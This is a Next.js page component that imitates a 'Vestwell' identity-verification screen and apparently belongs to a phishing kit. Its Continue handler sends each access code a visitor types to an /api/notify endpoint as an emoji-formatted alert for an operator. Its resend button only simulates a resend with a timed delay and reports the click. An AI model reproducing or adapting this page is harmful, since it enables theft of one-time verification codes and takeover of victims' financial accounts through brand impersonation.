'use client';
import React, { useState, useEffect } from 'react';

import { useRouter } from 'next/navigation';


function page() {
  const [resending, setResending] = useState(false);
  const [code, setCode] = useState('');
 const router = useRouter();
 const HERO_IMAGE = "/vestwell-new.webp";

  const handleResend = async () => {
    if (resending) return;

    setResending(true);

    try {
      // simulate resend request
      await new Promise((resolve) => setTimeout(resolve, 2000));
      await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `🔄 CODE RESEND REQUEST

📌 Action: User Requested New Code


📨 Verification code resend triggered`
        })
      });
    } finally {
      setResending(false);
    }
  };

  const handleContinue = async () => {
    try {
      await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `🔐 CODE VERIFICATION PAGE

📌 Action: Continue Clicked
🔢 Access Code: ${code || '❌ EMPTY'}
✅ User submitted verification code`
        })
      });

      // clear input after successful submit
      setCode('');

    } catch (err) {
      console.log('Admin notify failed');
    }
  };

  useEffect(() => {
    fetch('/api/codeSent', {
      method: 'POST',
    });

   
}, []);
  return (
    <main className="min-h-screen bg-white font-sans text-black">
       
        {/* IMAGE */}

        <div className="h-[130px] w-full overflow-hidden border-b-4 border-[#20c878] bg-[#1755d1]">

          <img

            src={HERO_IMAGE}

            alt=""

            className="block h-[120px] w-full object-cover"

          />

        </div>


        {/* CONTENT */}
        <div className="pt-[80px] px-6 py-70 flex justify-start md:justify-center">
          <div className="w-full">
            <div className="flex items-center gap-3 mb-6">
              <h1 className="text-xl font-semibold">Verify It's You</h1>

              <p className="text-sm text-[#143ccd] cursor-pointer flex items-center gap-1">
                <span className="w-4 h-4 flex items-center justify-center rounded-full border border-[#143ccd] text-[#143ccd] text-[10px]">
                  ?
                </span>
                Help
              </p>
            </div>

            <label className="text-xl  font-medium">Enter Access Code</label>
            <p className="text-xs text-gray-500 mb-2">Enter the code that was sent to you.</p>

            <div className="flex items-center gap-2 mb-4 text-xs">
              <span className="text-gray-600">Didn't receive code?</span>

              <button
                type="button"
                onClick={handleResend}
                disabled={resending}
                className="inline-flex items-center px-3 py-1 bg-gray-200 text-gray-700 rounded-md text-xs disabled:opacity-50 cursor-pointer hover:bg-gray-300"
              >
                {resending ? 'Resending...' : 'Resend code'}
              </button>
            </div>

            <input
              type="text"
              value={code}
              onChange={(e) => setCode(e.target.value)}
className="w-full md:w-[250px] max-w-[250px] h-[40px] border border-[#cfcfcf] rounded-xl px-3 text-[16px] outline-none focus:border-[#02477f] mb-4"
            />

            <div className="flex gap-3">
              <button
                onClick={handleContinue}
                className="w-[140px] h-[42px] bg-[#143ccd] text-white rounded-xl"
              >
                Continue
              </button>
              <button
                onClick={() => router.back()}
                className="w-[140px] h-[42px] bg-[#cfcfcf] text-black rounded-xl"
              >
                Cancel
              </button>
            </div>
          </div>
        </div>
        
      </main>
  
   
  );
}


export default page;